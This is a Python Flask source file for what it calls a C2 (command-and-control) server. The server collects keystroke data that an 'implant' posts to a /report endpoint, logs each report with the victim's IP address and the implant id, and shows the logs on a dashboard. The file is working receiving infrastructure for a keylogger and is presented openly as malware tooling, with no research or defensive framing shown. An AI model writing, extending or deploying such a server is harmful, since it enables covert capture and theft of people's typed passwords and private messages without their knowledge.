from flask import Flask, request, render_template, jsonify
import datetime
import pandas as pd
import csv

app = Flask(__name__)
LOG_FILE = 'c2_log.csv'

# Set up the log file with headers if it doesn't exist
try:
    with open(LOG_FILE, 'x', newline='') as file:
        writer = csv.writer(file)
        writer.writerow(['timestamp', 'source_ip', 'implant_id', 'data'])
except FileExistsError:
    pass

# --- PLACEHOLDER for decryption. Use the same library as the client. ---
def decrypt_data(data):
    """Placeholder function for decrypting received data."""
    # In a real scenario, you would decrypt the data using your shared key.
    return data

@app.route('/')
def dashboard():
    """Renders the dashboard page."""
    # The dashboard will fetch data dynamically from /api/logs
    return render_template('dashboard.html')

@app.route('/api/logs')
def api_logs():
    """Provides C2 log data as JSON."""
    try:
        df = pd.read_csv(LOG_FILE)
        df = df.sort_values(by='timestamp', ascending=False)
        # Convert dataframe to a list of dictionaries for easy JSON conversion
        logs = df.to_dict(orient='records')
        return jsonify(logs)
    except (FileNotFoundError, pd.errors.EmptyDataError):
        return jsonify([])

@app.route('/report', methods=['POST'])
def report():
    """Receives and logs data from the implant."""
    if not request.is_json:
        return "Bad Request: JSON expected", 400

    content = request.get_json()
    
    # Decrypt the received data
    keystrokes = decrypt_data(content.get('data', ''))

    # Log the decrypted data
    with open(LOG_FILE, 'a', newline='') as file:
        writer = csv.writer(file)
        writer.writerow([
            datetime.datetime.now().isoformat(),
            request.remote_addr,
            content.get('id', 'unknown'),
            keystrokes
        ])

    print(f"Received log from {content.get('id')} ({request.remote_addr}): {keystrokes}")
    
    # In a real C2, the implant would check a '/commands' endpoint.
    # For simplicity, we just return a confirmation.
    return jsonify({"status": "received"}), 200

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)